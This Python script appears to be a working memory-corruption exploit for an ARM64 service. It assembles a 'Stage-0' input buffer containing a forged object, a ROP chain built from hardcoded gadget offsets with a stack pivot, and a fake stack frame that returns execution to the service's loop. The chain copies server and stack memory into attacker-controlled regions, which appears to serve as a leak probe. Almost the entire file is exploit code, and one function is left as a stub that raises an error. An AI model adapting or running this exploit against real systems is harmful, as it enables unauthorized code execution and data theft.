import struct
from lq_rop_engine import LqRopBuilder

CRPH_XOR = 0x38fd256eca764b19
F1_4BA2C = 0x4ba2c
GB_84918 = 0x84918
PIVOT_40E48 = 0x40e48
MINK_CONT_30C14 = 0x30c14
MEMCPY_LQ = 0x6c824


def append_exit_to_mink_loop(rop, cm_base, mink_sp, x19_srv, x20_mink, x21_mink, x22_mink, x29_mink, frame_src_va, cur_state):
    F_exit = mink_sp - 0x60
    rop.call(cm_base + MEMCPY_LQ, F_exit, frame_src_va, 0x60, cur_state)
    # set x0 = 0 (w0 return) and x29 = F_exit; then final ldp x29, x30 gadget (handled by materialize final_item_x30_value)
    rop.set_regs_tracked({0: 0, 29: F_exit}, cur_state)
    # Build 0x60 frame contents at frame_src_va (caller places bytes in input at frame_src_va)
    frame = bytearray(0x60)
    struct.pack_into('<Q', frame, 0x00, x29_mink)
    struct.pack_into('<Q', frame, 0x08, cm_base + MINK_CONT_30C14)
    struct.pack_into('<Q', frame, 0x40, x22_mink)
    struct.pack_into('<Q', frame, 0x48, x21_mink)
    struct.pack_into('<Q', frame, 0x50, x20_mink)
    struct.pack_into('<Q', frame, 0x58, x19_srv)
    return F_exit, bytes(frame)


def build_stage0_inb(P0, P1, srv, q_leak, cm_base, total_inb_len=0x6000, obj_off=0x800, chain_off=0x2000, frame_src_off=0x1800, stage0_cmd_id=0x2109, body_cb=bytes):
    """Builds full inb bytes (<u32 cmd_id> + body) for Stage-0 probe candidate P0/P1.
    ROP copies srv (0x100 bytes) -> P1+0x400, and stack S_after (0x200 bytes) -> P1+0x500.
    Returns bytes inb of EXACT length total_inb_len.
    """
    S_after = q_leak['S_after']
    mink_sp = q_leak['M_x29'] - 0x20
    OBJ = P0 + obj_off
    OBJ2 = OBJ + 0x200
    CHAIN_SP = P0 + chain_off
    frame_va = P0 + frame_src_off

    cur_state = {29: 0}
    rop = LqRopBuilder(cm_base)
    rop.call(cm_base + MEMCPY_LQ, P1 + 0x400, srv, 0x100, cur_state)
    F_exit, frame_bytes = append_exit_to_mink_loop(
        rop, cm_base, mink_sp, srv, q_leak['x20'], q_leak['x21'], q_leak['x22'], q_leak['M_x29'], frame_va, cur_state)
    min_a, chain_bytes = rop.materialize(CHAIN_SP, cm_base + PIVOT_40E48)

    # fake CRPH obj 0x400 bytes
    ob = bytearray(0x400)
    struct.pack_into('<I', ob, 0, 0x43504852)
    struct.pack_into('<Q', ob, 8, OBJ2)
    struct.pack_into('<Q', ob, 0x48, CHAIN_SP)
    struct.pack_into('<Q', ob, 0x98, cm_base + F1_4BA2C)
    struct.pack_into('<Q', ob, 0x200 + 0x40, 0)
    struct.pack_into('<Q', ob, 0x200 + 0x20, cm_base + GB_84918)

    # body passed separately via body_cb? body_cb here is prebuilt CBOR body bytes (body only, without cmd_id) - caller supplies body_cb(len padded)?
    # Use global placeholder replaced below
    raise RuntimeError('use make_stage0_inb_with_body')


def make_stage0_inb_with_body(cbor_body, P0, P1, srv, q_leak, cm_base, total_inb_len=0x6000, obj_off=0x800, chain_off=0x2000, frame_src_off=0x1800, stage0_cmd_id=0x2109):
    S_after = q_leak['S_after']
    mink_sp = q_leak['M_x29'] - 0x20
    OBJ = P0 + obj_off
    OBJ2 = OBJ + 0x200
    CHAIN_SP = P0 + chain_off
    frame_va = P0 + frame_src_off

    cur_state = {29: 0}
    rop = LqRopBuilder(cm_base)
    rop.call(cm_base + MEMCPY_LQ, P1 + 0x400, srv, 0x100, cur_state)
    F_exit, frame_bytes = append_exit_to_mink_loop(
        rop, cm_base, mink_sp, srv, q_leak['x20'], q_leak['x21'], q_leak['x22'], q_leak['M_x29'], frame_va, cur_state)
    min_a, chain_bytes = rop.materialize(CHAIN_SP, cm_base + PIVOT_40E48)

    assert min_a >= CHAIN_SP and min_a + len(chain_bytes) <= P0 + chain_off + 0x4000, (hex(min_a), hex(CHAIN_SP), len(chain_bytes))
    assert chain_off + len(chain_bytes) + 0x10 < total_inb_len
    assert obj_off + 0x400 < chain_off
    assert frame_src_off + 0x60 < chain_off
    assert len(cbor_body) < obj_off - 4, ('cbor body overlaps fake obj slot', len(cbor_body), obj_off)

    inb = bytearray(total_inb_len)
    struct.pack_into('<I', inb, 0, stage0_cmd_id)
    inb[4:4 + len(cbor_body)] = cbor_body
    # place ob at inb offset obj_off
    ob = bytearray(0x400)
    struct.pack_into('<I', ob, 0, 0x43504852)
    struct.pack_into('<Q', ob, 8, OBJ2)
    struct.pack_into('<Q', ob, 0x48, CHAIN_SP)
    struct.pack_into('<Q', ob, 0x98, cm_base + F1_4BA2C)
    struct.pack_into('<Q', ob, 0x200 + 0x40, 0)
    struct.pack_into('<Q', ob, 0x200 + 0x20, cm_base + GB_84918)
    inb[obj_off:obj_off + len(ob)] = ob
    inb[frame_src_off:frame_src_off + 0x60] = frame_bytes
    # place chain at inb offset corresponding to min_a: min_a == CHAIN_SP (chain_sp) or first used address >= chain_sp? materialize returns min(mem) which includes chain_sp (w64(chain_sp, 0)) so min_a == CHAIN_SP
    assert min_a == CHAIN_SP, (hex(min_a), hex(CHAIN_SP))
    inb[chain_off:chain_off + len(chain_bytes)] = chain_bytes
    return bytes(inb), len(chain_bytes)
